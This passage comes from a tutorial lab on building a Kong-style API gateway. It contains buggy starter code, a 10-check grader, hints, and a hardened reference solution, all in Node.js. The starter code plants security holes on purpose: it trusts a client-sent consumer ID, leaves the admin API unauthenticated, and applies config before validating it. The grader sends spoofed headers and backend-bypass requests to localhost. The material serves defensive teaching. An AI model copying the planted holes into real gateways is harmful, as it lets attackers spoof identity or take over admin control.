    res.end(JSON.stringify({ created: body.name ?? 'unnamed' }));
    return;
  }

  <span class="tok-comment">// BUG (TODO 4c): overwrites liveConfig BEFORE validating — broken YAML wipes live routes!</span>
  if (req.method === 'POST' &amp;&amp; req.url === '/config') {
    const nextCfg = JSON.parse((await readBody(req)) || '{}');
    liveConfig = { ...liveConfig, ...nextCfg };
    res.writeHead(201, { 'content-type': 'application/json' });
    res.end(JSON.stringify({ reloaded: true }));
    return;
  }

  res.writeHead(404, { 'content-type': 'application/json' });
  res.end(JSON.stringify({ error: 'Admin endpoint not found' }));
});

<span class="tok-comment">// ---- 5. Built-in 10-point Chapter 0 Lab Grader ----</span>
async function runGrader() {
  const results = [];
  const check = (id, pts, title, passed, detail) =&gt; {
    results.push({ id, pts, title, passed, detail });
    console.log(&#96;[&#36;{passed ? 'PASS' : 'FAIL'}] (&#36;{passed ? pts : 0}/&#36;{pts}) &#36;{id} &#36;{title} -&gt; &#36;{detail}&#96;);
  };

  const rHealth = await fetch(&#96;http://127.0.0.1:&#36;{PORT_PROXY}/healthz&#96;);
  check('C1', 1, 'Proxy /healthz smoke-test', rHealth.status === 200, &#96;HTTP &#36;{rHealth.status}&#96;);

  const rEquip = await fetch(&#96;http://127.0.0.1:&#36;{PORT_PROXY}/api/equipment/items&#96;, {
    headers: { 'x-api-key': 'key-free-01' },
  });
  const equipJson = await rEquip.json();
  check(
    'C2', 1, 'Route /api/equipment/items strips prefix to /items',
    rEquip.status === 200 &amp;&amp; equipJson.service === 'equipment-node' &amp;&amp; equipJson.path === '/items',
    &#96;HTTP &#36;{rEquip.status}, path=&#36;{equipJson.path}&#96;
  );

  const rNoKey = await fetch(&#96;http://127.0.0.1:&#36;{PORT_PROXY}/api/lockers/available&#96;);
  check('C3', 1, 'Missing API key blocked at door (401)', rNoKey.status === 401, &#96;HTTP &#36;{rNoKey.status}&#96;);

  await fetch(&#96;http://127.0.0.1:&#36;{PORT_PROXY}/api/lockers/available&#96;, { headers: { 'x-api-key': 'key-free-01' } });
  const rLimit = await fetch(&#96;http://127.0.0.1:&#36;{PORT_PROXY}/api/lockers/available&#96;, {
    headers: { 'x-api-key': 'key-free-01' },
  });
  check(
    'C4', 1, 'Free consumer exceeds limit=2 -&gt; 429 + Retry-After',
    rLimit.status === 429 &amp;&amp; Boolean(rLimit.headers.get('retry-after')),
    &#96;HTTP &#36;{rLimit.status}, Retry-After=&#36;{rLimit.headers.get('retry-after') ?? 'none'}&#96;
  );

  const rSpoof = await fetch(&#96;http://127.0.0.1:&#36;{PORT_PROXY}/api/lockers/available&#96;, {
    headers: { 'x-api-key': 'key-pro-01', 'x-consumer-id': 'admin-spoofed' },
  });
  const spoofJson = await rSpoof.json();
  check(
    'C5', 1, 'Spoofed x-consumer-id overwritten to real consumer',
    rSpoof.status === 200 &amp;&amp; spoofJson.consumer === 'club-pro',
    &#96;HTTP &#36;{rSpoof.status}, consumer=&#36;{spoofJson.consumer ?? 'none'}&#96;
  );

  const rBypass = await fetch(&#96;http://127.0.0.1:&#36;{PORT_LOCKERS}/available&#96;);
  check('C6', 1, 'Direct bypass to lockers-spring blocked (403)', rBypass.status === 403, &#96;HTTP &#36;{rBypass.status}&#96;);

  const reqId = rSpoof.headers.get('x-request-id');
  check('C7', 1, 'Gateway returns X-Request-Id header', Boolean(reqId), &#96;X-Request-Id=&#36;{reqId ?? 'missing'}&#96;);

  const rAdminNoAuth = await fetch(&#96;http://127.0.0.1:&#36;{PORT_ADMIN}/status&#96;);
  check('C8', 1, 'Admin API rejects call without admin token (403)', rAdminNoAuth.status === 403, &#96;HTTP &#36;{rAdminNoAuth.status}&#96;);

  const rInc = await fetch(&#96;http://127.0.0.1:&#36;{PORT_ADMIN}/routes&#96;, {
    method: 'POST',
    headers: { 'content-type': 'application/json', 'x-admin-token': ADMIN_TOKEN },
    body: JSON.stringify({ name: 'rogue', prefix: '/rogue', service: 'lockers-svc' }),
  });
  check('C9', 1, 'DB-less Admin API blocks incremental POST /routes (405)', rInc.status === 405, &#96;HTTP &#36;{rInc.status}&#96;);

  const rBadCfg = await fetch(&#96;http://127.0.0.1:&#36;{PORT_ADMIN}/config&#96;, {
    method: 'POST',
    headers: { 'content-type': 'application/json', 'x-admin-token': ADMIN_TOKEN },
    body: JSON.stringify({
      services: { 'equipment-svc': &#96;http://127.0.0.1:&#36;{PORT_EQUIPMENT}&#96; },
      routes: [{ name: 'bad-route', prefix: '/api/ghost', service: 'missing-svc', stripPath: true }],
    }),
  });
  const rAfterBad = await fetch(&#96;http://127.0.0.1:&#36;{PORT_PROXY}/api/lockers/available&#96;, {
    headers: { 'x-api-key': 'key-pro-01' },
  });
  check(
    'C10', 1, 'Broken POST /config rejected (400) &amp; live routes survive (200)',
    rBadCfg.status === 400 &amp;&amp; rAfterBad.status === 200,
    &#96;reload=HTTP &#36;{rBadCfg.status}, liveRouteAfter=HTTP &#36;{rAfterBad.status}&#96;
  );

  const earned = results.reduce((sum, r) =&gt; sum + (r.passed ? r.pts : 0), 0);
  console.log(&#96;&#92;n=== LAB 0 STARTER SCORE: &#36;{earned}/10 (pass threshold: 7/10) ===&#96;);
  process.exitCode = earned === 10 ? 0 : 1;
}

const safetyTimer = setTimeout(() =&gt; {
  console.error('Safety timeout hit — exiting.');
  process.exit(1);
}, 10000);
safetyTimer.unref();

try {
  await Promise.all([
    listen(equipmentService, PORT_EQUIPMENT),
    listen(lockersService, PORT_LOCKERS),
    listen(proxyServer, PORT_PROXY),
    listen(adminServer, PORT_ADMIN),
  ]);
  await runGrader();
} finally {
  clearTimeout(safetyTimer);
  await Promise.all([
    close(proxyServer),
    close(adminServer),
    close(equipmentService),
    close(lockersService),
  ]);
}</code></pre>

<p>Real baseline output when running <code>node chay/api-gateway-0-3-lab/01-starter-gateway.mjs</code> before your fixes (exits with code <code>1</code> because <code>earned &lt; 10</code>):</p>
<div class="out">[PASS] (1/1) C1 Proxy /healthz smoke-test -&gt; HTTP 200
[FAIL] (0/1) C2 Route /api/equipment/items strips prefix to /items -&gt; HTTP 404, path=/api/equipment/items
[FAIL] (0/1) C3 Missing API key blocked at door (401) -&gt; HTTP 200
[FAIL] (0/1) C4 Free consumer exceeds limit=2 -&gt; 429 + Retry-After -&gt; HTTP 200, Retry-After=none
[FAIL] (0/1) C5 Spoofed x-consumer-id overwritten to real consumer -&gt; HTTP 200, consumer=admin-spoofed
[FAIL] (0/1) C6 Direct bypass to lockers-spring blocked (403) -&gt; HTTP 200
[FAIL] (0/1) C7 Gateway returns X-Request-Id header -&gt; X-Request-Id=missing
[FAIL] (0/1) C8 Admin API rejects call without admin token (403) -&gt; HTTP 200
[FAIL] (0/1) C9 DB-less Admin API blocks incremental POST /routes (405) -&gt; HTTP 201
[FAIL] (0/1) C10 Broken POST /config rejected (400) &amp; live routes survive (200) -&gt; reload=HTTP 201, liveRouteAfter=HTTP 404

=== LAB 0 STARTER SCORE: 1/10 (pass threshold: 7/10) ===</div>

<p>Look closely at <code>C5</code> and <code>C10</code> in that real output: in <code>C5</code>, the attacker sent <code>x-consumer-id: admin-spoofed</code> and <code>lockers-spring</code> happily believed it! And in <code>C10</code>, posting a broken config returned <code>HTTP 201</code> and immediately wiped out the live <code>/api/lockers/available</code> route (turning it into <code>HTTP 404</code>).</p>

<div class="pitfall co-tieu-de"><p><strong>Trap — forgetting <code>127.0.0.1:8001:8001</code> or writing <code>localhost</code> inside Docker <code>kong.yml</code>.</strong> Two classic Section 0 mistakes kill real Kong setups on day one. First, writing <code>ports: ["8001:8001"]</code> exposes Kong&#39;s Admin API on <code>0.0.0.0</code> across the network (on Linux servers Docker&#39;s iptables rules can even bypass UFW!); always bind <code>127.0.0.1:8001:8001</code> on the host while keeping <code>KONG_ADMIN_LISTEN=0.0.0.0:8001</code> inside the container. Second, writing <code>url: http://localhost:21432</code> inside <code>kong.yml</code> makes Kong call <em>itself</em> inside its own container and return <code>502 Bad Gateway</code> — use the Docker Compose service name or <code>http://host.docker.internal:&lt;port&gt;</code> instead.</p></div>

<div class="pitfall co-tieu-de"><p><strong>Trap — trusting client headers or mutating live config before validation.</strong> Never forward raw <code>x-consumer-id</code> from an untrusted client to backend services, and never overwrite <code>liveConfig</code> before validating every route&#39;s target service. If a bad declarative push wipes your routing table before failing, every healthy API endpoint drops to <code>404</code> or <code>502</code> in one second — the exact "bad config propagates globally" class of outage discussed in Section 0.</p></div>

<h3>💡 Three-tier hints (try first before reading)</h3>
<p>Attempt the fixes on your own copy of <code>01-starter-gateway.mjs</code> first. Read Tier 1 if you need direction; only look at Tier 2 or Tier 3 if a specific check stays red.</p>

<div class="lz-map">
  <div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">Tier 1 — Direction (where each bug lives)</div><div class="lz-nsub"><strong>C2:</strong> check <code>stripPath</code> in <code>liveConfig.routes</code>. <strong>C3–C4:</strong> run key lookup and a per-consumer <code>Map</code> counter right after route matching, before calling <code>fetch()</code>. <strong>C5–C6:</strong> build fresh upstream headers from verified <code>consumer.id</code> + <code>INTERNAL_SECRET</code>, and verify that secret at the top of both backend servers. <strong>C7–C10:</strong> wrap responses in a helper that adds <code>x-request-id</code> + access log, guard <code>adminServer</code> with <code>ADMIN_TOKEN</code>, return <code>405</code> on <code>POST /routes</code>, and validate <code>candidate</code> before assigning <code>liveConfig</code>.</div></div></div>
  <div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">Tier 2 — Pinpointing the subtle edge cases</div><div class="lz-nsub">Why did <code>C4</code> expect <code>429</code> on the second call inside <code>C4</code>? Because <code>C2</code> ALREADY consumed 1 of <code>student-free</code>&#39;s 2 requests per minute! Make sure your counter keys by <code>consumer.id</code> (across all routes), not by URL path, and sets <code>retry-after</code> in seconds. For <code>C10</code>, check that every <code>r</code> in <code>candidate.routes</code> points to a key that exists in <code>candidate.services</code> (<code>!cfg.services[r.service]</code>).</div></div></div>
  <div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">Tier 3 — Near-solution checklist before opening the reference</div><div class="lz-nsub">1) Set <code>stripPath: true</code> on <code>equipment-route</code>. 2) If <code>!consumer</code> return <code>401</code>. 3) Increment <code>bucket.count</code>; if <code>bucket.count &gt; consumer.limitPerMin</code> return <code>429</code> with <code>ratelimit-limit</code>, <code>ratelimit-remaining</code>, <code>ratelimit-reset</code>, <code>retry-after</code>. 4) Forward ONLY explicit headers: <code>x-consumer-id: consumer.id</code>, <code>x-request-id: reqId</code>, <code>x-internal-gateway-secret: INTERNAL_SECRET</code>. 5) Only overwrite <code>liveConfig</code> after <code>validateDeclarativeConfig(candidate) === null</code>.</div></div></div>
</div>

<h3>📏 Grading rubric (10 points total, pass at 7/10)</h3>
<table>
  <thead>
    <tr><th>Check</th><th>Skill verified from Section 0</th><th>Expected behavior</th><th>Points</th></tr>
  </thead>
  <tbody>
    <tr><td><code>C1</code></td><td>Smoke-test health endpoint (Lesson 0.9 / 0.2)</td><td><code>GET /healthz</code> returns <code>200 OK</code></td><td>1</td></tr>
    <tr><td><code>C2</code></td><td>Route prefix &amp; <code>strip_path</code> (Lesson 0.8 / 0.2)</td><td><code>/api/equipment/items</code> reaches <code>equipment-node</code> as <code>/items</code> (<code>200</code>)</td><td>1</td></tr>
    <tr><td><code>C3</code></td><td>Front-door authentication (Lesson 0.8)</td><td>Missing <code>x-api-key</code> rejected with <code>401</code> before hitting backend</td><td>1</td></tr>
    <tr><td><code>C4</code></td><td>Per-consumer rate limit &amp; RFC 6585 (Lesson 0.8 / 0.1)</td><td>3rd request for <code>student-free</code> (limit 2) returns <code>429</code> + <code>Retry-After</code></td><td>1</td></tr>
    <tr><td><code>C5</code></td><td>Anti-spoofing identity forwarding (Lesson 0.8)</td><td>Client <code>x-consumer-id: admin-spoofed</code> overwritten to <code>club-pro</code></td><td>1</td></tr>
    <tr><td><code>C6</code></td><td>Closing the backdoor (Lesson 0.8 / 0.1)</td><td>Direct request to <code>lockers-spring</code> port returns <code>403</code></td><td>1</td></tr>
    <tr><td><code>C7</code></td><td>Correlation ID &amp; access log (Lesson 0.8 / 0.9)</td><td>Responses include <code>X-Request-Id</code> and log shows route + latency</td><td>1</td></tr>
    <tr><td><code>C8</code></td><td>Admin API protection (Lesson 0.2)</td><td>Unauthenticated call to Admin API returns <code>403</code></td><td>1</td></tr>
    <tr><td><code>C9</code></td><td>DB-less immutability (Lesson 0.2)</td><td>Incremental <code>POST /routes</code> returns <code>405 Method Not Allowed</code></td><td>1</td></tr>
    <tr><td><code>C10</code></td><td>Atomic declarative reload (Lesson 0.2)</td><td>Broken <code>POST /config</code> returns <code>400</code> and live routes stay <code>200</code></td><td>1</td></tr>
  </tbody>
</table>

<h3>✅ Reference solution (read only after trying)</h3>
<p>Compare your fixes against <code>chay/api-gateway-0-3-lab/02-reference-solution.mjs</code> (uses ports <code>21440–21443</code> so it never collides with the starter ports):</p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/api-gateway-0-3-lab/02-reference-solution.mjs</span>
<span class="tok-comment">// Reference Solution for Lab 0: "Campus Locker &amp; Equipment Hub" — passes all 10/10 checks.</span>
<span class="tok-comment">// Run with Node 22+: node chay/api-gateway-0-3-lab/02-reference-solution.mjs</span>
import http from 'node:http';

const PORT_PROXY = 21440;
const PORT_ADMIN = 21441;
const PORT_EQUIPMENT = 21442;
const PORT_LOCKERS = 21443;

const INTERNAL_SECRET = 'hub-internal-secret-ch0';
const ADMIN_TOKEN = 'admin-local-token-ch0';

const listen = (server, port) =&gt;
  new Promise((resolve, reject) =&gt; {
    server.once('error', reject);
    server.listen(port, '127.0.0.1', () =&gt; resolve());
  });

const close = (server) =&gt;
  new Promise((resolve) =&gt; server.close(() =&gt; resolve()));

const readBody = (req) =&gt;
  new Promise((resolve) =&gt; {
    const chunks = [];
    req.on('data', (c) =&gt; chunks.push(c));
    req.on('end', () =&gt; resolve(Buffer.concat(chunks).toString('utf8')));
  });

<span class="tok-comment">// ---- 1. Locked upstream services (reject direct bypass without INTERNAL_SECRET) ----</span>
function createProtectedService(serviceName, expectedPath, payloadKey, items) {
  return http.createServer((req, res) =&gt; {
    if (req.headers['x-internal-gateway-secret'] !== INTERNAL_SECRET) {
      res.writeHead(403, { 'content-type': 'application/json' });
      res.end(JSON.stringify({ service: serviceName, error: 'Forbidden: direct bypass blocked' }));
      return;
    }
    if (req.url === expectedPath) {
      res.writeHead(200, { 'content-type': 'application/json' });
      res.end(
        JSON.stringify({
          service: serviceName,
          path: req.url,
          consumer: req.headers['x-consumer-id'] ?? 'anonymous',
          requestId: req.headers['x-request-id'] ?? 'none',
          [payloadKey]: items,
        })
      );
      return;
    }
    res.writeHead(404, { 'content-type': 'application/json' });
    res.end(JSON.stringify({ service: serviceName, error: 'Not found', path: req.url }));
  });
}

const equipmentService = createProtectedService(
  'equipment-node', '/items', 'items', ['Oscilloscope-01', 'RaspberryPi-5']
);
const lockersService = createProtectedService(
  'lockers-spring', '/available', 'lockers', ['B1-04', 'B1-09']
);

<span class="tok-comment">// ---- 2. Declarative DB-less state + validation helper ----</span>
let liveConfig = {
  mode: 'db-less',
  services: {
    'equipment-svc': &#96;http://127.0.0.1:&#36;{PORT_EQUIPMENT}&#96;,
    'lockers-svc': &#96;http://127.0.0.1:&#36;{PORT_LOCKERS}&#96;,
  },
  routes: [
    { name: 'equipment-route', prefix: '/api/equipment', service: 'equipment-svc', stripPath: true },
    { name: 'lockers-route', prefix: '/api/lockers', service: 'lockers-svc', stripPath: true },
  ],
  consumers: {
    'key-free-01': { id: 'student-free', limitPerMin: 2 },
    'key-pro-01': { id: 'club-pro', limitPerMin: 5 },
  },
};

function validateDeclarativeConfig(cfg) {
  if (!cfg || typeof cfg !== 'object') return 'config must be a JSON object';
  if (!cfg.services || typeof cfg.services !== 'object' || Object.keys(cfg.services).length === 0) {
    return 'config must define at least one service';
  }
  if (!Array.isArray(cfg.routes) || cfg.routes.length === 0) {
    return 'config must define at least one route';
  }
  for (const r of cfg.routes) {
    if (!r.name || !r.prefix || !r.service) {
      return &#96;route missing required fields (name/prefix/service)&#96;;
    }
    if (!cfg.services[r.service]) {
      return &#96;route "&#36;{r.name}" references unknown service "&#36;{r.service}"&#96;;
    }
  }
  return null;
}

<span class="tok-comment">// Per-consumer 60s counters from first request (in-memory like Kong policy: local,</span>
<span class="tok-comment">// though Kong aligns windows to the wall-clock minute)</span>
const counters = new Map();
let seq = 0;

<span class="tok-comment">// ---- 3. Fixed Gateway Proxy (port 21440) ----</span>
const proxyServer = http.createServer(async (req, res) =&gt; {
  const startMs = performance.now();
  const reqId = &#96;gw-&#36;{String(++seq).padStart(3, '0')}&#96;;

  const send = (status, bodyObj, extraHeaders = {}, logTarget = 'gateway') =&gt; {
    const ms = (performance.now() - startMs).toFixed(1);
    res.writeHead(status, {
      'content-type': 'application/json',
      'x-request-id': reqId,
      ...extraHeaders,
    });
    res.end(typeof bodyObj === 'string' ? bodyObj : JSON.stringify(bodyObj));
    console.log(&#96;[GW-ACCESS] &#36;{reqId} &#36;{req.method} &#36;{req.url} -&gt; &#36;{logTarget} &#36;{status} (&#36;{ms}ms)&#96;);
  };

  if (req.url === '/healthz') {
    send(200, { status: 'ok', mode: liveConfig.mode }, {}, 'healthz');
    return;
  }

  const route = [...liveConfig.routes]
    .sort((a, b) =&gt; b.prefix.length - a.prefix.length)
    .find((r) =&gt; req.url.startsWith(r.prefix));

  if (!route) {
    send(404, { message: 'no Route matched with those values' }, {}, 'no-route');
    return;
  }

  const apiKey = req.headers['x-api-key'];
  const consumer = apiKey ? liveConfig.consumers[String(apiKey)] : null;
  if (!consumer) {
    send(401, { message: 'No API key found in request' }, {}, 'key-auth');
    return;
  }

  const now = Date.now();
  const bucket = counters.get(consumer.id) ?? { count: 0, resetAt: now + 60_000 };
  if (now &gt;= bucket.resetAt) {
    bucket.count = 0;
    bucket.resetAt = now + 60_000;
  }
  bucket.count += 1;
  counters.set(consumer.id, bucket);

  const remaining = Math.max(0, consumer.limitPerMin - bucket.count);
  const resetSec = Math.max(1, Math.ceil((bucket.resetAt - now) / 1000));
  const rlHeaders = {
    'ratelimit-limit': String(consumer.limitPerMin),
    'ratelimit-remaining': String(remaining),
    'ratelimit-reset': String(resetSec),
  };

  if (bucket.count &gt; consumer.limitPerMin) {
    send(
      429,
      { message: 'API rate limit exceeded' },
      { ...rlHeaders, 'retry-after': String(resetSec) },
      &#96;rate-limit:&#36;{consumer.id}&#96;
    );
    return;
  }

  let upstreamPath = req.url;
  if (route.stripPath) {
    upstreamPath = req.url.slice(route.prefix.length) || '/';
  }

  const baseUrl = liveConfig.services[route.service];
  try {
    const upstream = await fetch(&#96;&#36;{baseUrl}&#36;{upstreamPath}&#96;, {
      method: req.method,
      headers: {
        'x-consumer-id': consumer.id,
        'x-request-id': reqId,
        'x-internal-gateway-secret': INTERNAL_SECRET,
      },
    });
    const text = await upstream.text();
    send(upstream.status, text, rlHeaders, &#96;&#36;{route.service}&#36;{upstreamPath}&#96;);
  } catch {
    send(502, { message: 'Bad Gateway: upstream unreachable' }, rlHeaders, &#96;&#36;{route.service}:err&#96;);
  }
});

<span class="tok-comment">// ---- 4. Hardened DB-less Admin API (port 21441) ----</span>
const adminServer = http.createServer(async (req, res) =&gt; {
  if (req.headers['x-admin-token'] !== ADMIN_TOKEN) {
    res.writeHead(403, { 'content-type': 'application/json' });
    res.end(JSON.stringify({ error: 'Forbidden: Admin API requires valid token' }));
    return;
  }

  if (req.method === 'GET' &amp;&amp; req.url === '/status') {
    res.writeHead(200, { 'content-type': 'application/json' });
    res.end(
      JSON.stringify({
        mode: liveConfig.mode,
        services: Object.keys(liveConfig.services).length,
        routes: liveConfig.routes.length,
      })
    );
    return;
  }

  if (req.method === 'POST' &amp;&amp; req.url === '/routes') {
    res.writeHead(405, { 'content-type': 'application/json' });
    res.end(JSON.stringify({ message: 'cannot create routes in DB-less mode; use POST /config' }));
    return;
  }

  if (req.method === 'POST' &amp;&amp; req.url === '/config') {
    let candidate;
    try {
      candidate = JSON.parse((await readBody(req)) || '{}');
    } catch {
      res.writeHead(400, { 'content-type': 'application/json' });
      res.end(JSON.stringify({ error: 'Invalid JSON payload' }));
      return;
    }
    const err = validateDeclarativeConfig(candidate);
    if (err) {
      res.writeHead(400, { 'content-type': 'application/json' });
      res.end(JSON.stringify({ error: &#96;declarative validation failed: &#36;{err}&#96; }));
      return;
    }
    liveConfig = {
      ...liveConfig,
      services: candidate.services,
      routes: candidate.routes,
      consumers: candidate.consumers ?? liveConfig.consumers,
    };
    res.writeHead(201, { 'content-type': 'application/json' });
    res.end(JSON.stringify({ reloaded: true, services: Object.keys(liveConfig.services).length, routes: liveConfig.routes.length }));
    return;
  }

  res.writeHead(404, { 'content-type': 'application/json' });
  res.end(JSON.stringify({ error: 'Admin endpoint not found' }));
});

<span class="tok-comment">// ---- 5. Same 10-point Chapter 0 Lab Grader ----</span>
async function runGrader() {
  const results = [];
  const check = (id, pts, title, passed, detail) =&gt; {
    results.push({ id, pts, title, passed, detail });
    console.log(&#96;[&#36;{passed ? 'PASS' : 'FAIL'}] (&#36;{passed ? pts : 0}/&#36;{pts}) &#36;{id} &#36;{title} -&gt; &#36;{detail}&#96;);
  };

  const rHealth = await fetch(&#96;http://127.0.0.1:&#36;{PORT_PROXY}/healthz&#96;);
  check('C1', 1, 'Proxy /healthz smoke-test', rHealth.status === 200, &#96;HTTP &#36;{rHealth.status}&#96;);

  const rEquip = await fetch(&#96;http://127.0.0.1:&#36;{PORT_PROXY}/api/equipment/items&#96;, {
    headers: { 'x-api-key': 'key-free-01' },
  });
  const equipJson = await rEquip.json();
  check(
    'C2',
    1,
    'Route /api/equipment/items strips prefix to /items',
    rEquip.status === 200 &amp;&amp; equipJson.service === 'equipment-node' &amp;&amp; equipJson.path === '/items',
    &#96;HTTP &#36;{rEquip.status}, path=&#36;{equipJson.path}&#96;
  );

  const rNoKey = await fetch(&#96;http://127.0.0.1:&#36;{PORT_PROXY}/api/lockers/available&#96;);
  check('C3', 1, 'Missing API key blocked at door (401)', rNoKey.status === 401, &#96;HTTP &#36;{rNoKey.status}&#96;);

  await fetch(&#96;http://127.0.0.1:&#36;{PORT_PROXY}/api/lockers/available&#96;, { headers: { 'x-api-key': 'key-free-01' } });
  const rLimit = await fetch(&#96;http://127.0.0.1:&#36;{PORT_PROXY}/api/lockers/available&#96;, {
    headers: { 'x-api-key': 'key-free-01' },
  });
  check(
    'C4',
    1,
    'Free consumer exceeds limit=2 -&gt; 429 + Retry-After',
    rLimit.status === 429 &amp;&amp; Boolean(rLimit.headers.get('retry-after')),
    &#96;HTTP &#36;{rLimit.status}, Retry-After=&#36;{rLimit.headers.get('retry-after') ?? 'none'}&#96;
  );

  const rSpoof = await fetch(&#96;http://127.0.0.1:&#36;{PORT_PROXY}/api/lockers/available&#96;, {
    headers: { 'x-api-key': 'key-pro-01', 'x-consumer-id': 'admin-spoofed' },
  });
  const spoofJson = await rSpoof.json();
  check(
    'C5',
    1,
    'Spoofed x-consumer-id overwritten to real consumer',
    rSpoof.status === 200 &amp;&amp; spoofJson.consumer === 'club-pro',
    &#96;HTTP &#36;{rSpoof.status}, consumer=&#36;{spoofJson.consumer ?? 'none'}&#96;
  );

  const rBypass = await fetch(&#96;http://127.0.0.1:&#36;{PORT_LOCKERS}/available&#96;);
  check('C6', 1, 'Direct bypass to lockers-spring blocked (403)', rBypass.status === 403, &#96;HTTP &#36;{rBypass.status}&#96;);

  const reqId = rSpoof.headers.get('x-request-id');
  check('C7', 1, 'Gateway returns X-Request-Id header', Boolean(reqId), &#96;X-Request-Id=&#36;{reqId ?? 'missing'}&#96;);

  const rAdminNoAuth = await fetch(&#96;http://127.0.0.1:&#36;{PORT_ADMIN}/status&#96;);
  check('C8', 1, 'Admin API rejects call without admin token (403)', rAdminNoAuth.status === 403, &#96;HTTP &#36;{rAdminNoAuth.status}&#96;);

  const rInc = await fetch(&#96;http://127.0.0.1:&#36;{PORT_ADMIN}/routes&#96;, {
    method: 'POST',
    headers: { 'content-type': 'application/json', 'x-admin-token': ADMIN_TOKEN },
    body: JSON.stringify({ name: 'rogue', prefix: '/rogue', service: 'lockers-svc' }),
  });
  check('C9', 1, 'DB-less Admin API blocks incremental POST /routes (405)', rInc.status === 405, &#96;HTTP &#36;{rInc.status}&#96;);

  const rBadCfg = await fetch(&#96;http://127.0.0.1:&#36;{PORT_ADMIN}/config&#96;, {
    method: 'POST',
    headers: { 'content-type': 'application/json', 'x-admin-token': ADMIN_TOKEN },
    body: JSON.stringify({
      services: { 'equipment-svc': &#96;http://127.0.0.1:&#36;{PORT_EQUIPMENT}&#96; },
      routes: [{ name: 'bad-route', prefix: '/api/ghost', service: 'missing-svc', stripPath: true }],
    }),
  });
  const rAfterBad = await fetch(&#96;http://127.0.0.1:&#36;{PORT_PROXY}/api/lockers/available&#96;, {
    headers: { 'x-api-key': 'key-pro-01' },
  });
  check(
    'C10',
    1,
    'Broken POST /config rejected (400) &amp; live routes survive (200)',
    rBadCfg.status === 400 &amp;&amp; rAfterBad.status === 200,
    &#96;reload=HTTP &#36;{rBadCfg.status}, liveRouteAfter=HTTP &#36;{rAfterBad.status}&#96;
  );

  const earned = results.reduce((sum, r) =&gt; sum + (r.passed ? r.pts : 0), 0);
  console.log(&#96;&#92;n=== LAB 0 REFERENCE SCORE: &#36;{earned}/10 (READY FOR MILESTONE 0) ===&#96;);
  process.exitCode = earned === 10 ? 0 : 1;
}

const safetyTimer = setTimeout(() =&gt; {
  console.error('Safety timeout hit — exiting.');
  process.exit(1);
}, 10000);
safetyTimer.unref();

try {
  await Promise.all([
    listen(equipmentService, PORT_EQUIPMENT),
    listen(lockersService, PORT_LOCKERS),
    listen(proxyServer, PORT_PROXY),
    listen(adminServer, PORT_ADMIN),
  ]);
  await runGrader();
} finally {
  clearTimeout(safetyTimer);
  await Promise.all([
    close(proxyServer),
    close(adminServer),
    close(equipmentService),
    close(lockersService),
  ]);
}</code></pre>

<p>Real output captured from <code>node chay/api-gateway-0-3-lab/02-reference-solution.mjs</code> (macOS arm64, Node v22.23.3 — one run, exit code <code>0</code>; millisecond timings vary on your machine):</p>
<div class="out">[GW-ACCESS] gw-001 GET /healthz -&gt; healthz 200 (0.0ms)
[PASS] (1/1) C1 Proxy /healthz smoke-test -&gt; HTTP 200
[GW-ACCESS] gw-002 GET /api/equipment/items -&gt; equipment-svc/items 200 (2.2ms)
[PASS] (1/1) C2 Route /api/equipment/items strips prefix to /items -&gt; HTTP 200, path=/items
[GW-ACCESS] gw-003 GET /api/lockers/available -&gt; key-auth 401 (0.0ms)
[PASS] (1/1) C3 Missing API key blocked at door (401) -&gt; HTTP 401
[GW-ACCESS] gw-004 GET /api/lockers/available -&gt; lockers-svc/available 200 (1.3ms)
[GW-ACCESS] gw-005 GET /api/lockers/available -&gt; rate-limit:student-free 429 (0.0ms)
[PASS] (1/1) C4 Free consumer exceeds limit=2 -&gt; 429 + Retry-After -&gt; HTTP 429, Retry-After=60
[GW-ACCESS] gw-006 GET /api/lockers/available -&gt; lockers-svc/available 200 (1.5ms)
[PASS] (1/1) C5 Spoofed x-consumer-id overwritten to real consumer -&gt; HTTP 200, consumer=club-pro
[PASS] (1/1) C6 Direct bypass to lockers-spring blocked (403) -&gt; HTTP 403
[PASS] (1/1) C7 Gateway returns X-Request-Id header -&gt; X-Request-Id=gw-006
[PASS] (1/1) C8 Admin API rejects call without admin token (403) -&gt; HTTP 403
[PASS] (1/1) C9 DB-less Admin API blocks incremental POST /routes (405) -&gt; HTTP 405
[GW-ACCESS] gw-007 GET /api/lockers/available -&gt; lockers-svc/available 200 (0.7ms)
[PASS] (1/1) C10 Broken POST /config rejected (400) &amp; live routes survive (200) -&gt; reload=HTTP 400, liveRouteAfter=HTTP 200

=== LAB 0 REFERENCE SCORE: 10/10 (READY FOR MILESTONE 0) ===</div>

<p><strong>Equivalent open-source Kong <code>kong:3.9</code> DB-less setup (for Docker on your machine):</strong> <em>(not run on the authoring machine — requires Docker; the exact behavior ran in the Node reference gateway above)</em>. Notice why we run two dedicated upstream containers inside Compose instead of pointing Kong at <code>02-reference-solution.mjs</code> on the host: the grader script closes its servers as soon as grading finishes and binds only <code>127.0.0.1</code> (which containers on Linux cannot reach via <code>host.docker.internal</code>), so Kong would return <code>502 Bad Gateway</code>. Putting both mock upstreams inside Compose lets Kong reach them by service name (<code>http://equipment-svc:3001</code> and <code>http://lockers-svc:3002</code>) on Linux, macOS and Windows while keeping backend ports completely off the host network. (<strong>Port-binding note:</strong> binding <code>0.0.0.0</code> inside a Compose container without <code>ports:</code> is private to Docker&#39;s internal network; if you ever run <code>03-mock-upstreams.mjs</code> directly on your host machine instead of inside Compose, do not bind <code>0.0.0.0</code> on an untrusted LAN without a firewall.)</p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/api-gateway-0-3-lab/03-mock-upstreams.mjs</span>
<span class="tok-comment">// Long-running upstream stub for Docker Compose (no host ports published).</span>
import http from 'node:http';

const INTERNAL_SECRET = 'hub-internal-secret-ch0';
const mode = process.argv[2] ?? 'equipment';
const config =
  mode === 'lockers'
    ? { port: 3002, name: 'lockers-spring', path: '/available', key: 'lockers', data: ['B1-04', 'B1-09'] }
    : { port: 3001, name: 'equipment-node', path: '/items', key: 'items', data: ['Oscilloscope-01', 'RaspberryPi-5'] };

const host = process.env.BIND_HOST ?? '0.0.0.0';
const port = Number(process.env.PORT ?? config.port);

http
  .createServer((req, res) =&gt; {
    if (req.headers['x-internal-gateway-secret'] !== INTERNAL_SECRET) {
      res.writeHead(403, { 'content-type': 'application/json' });
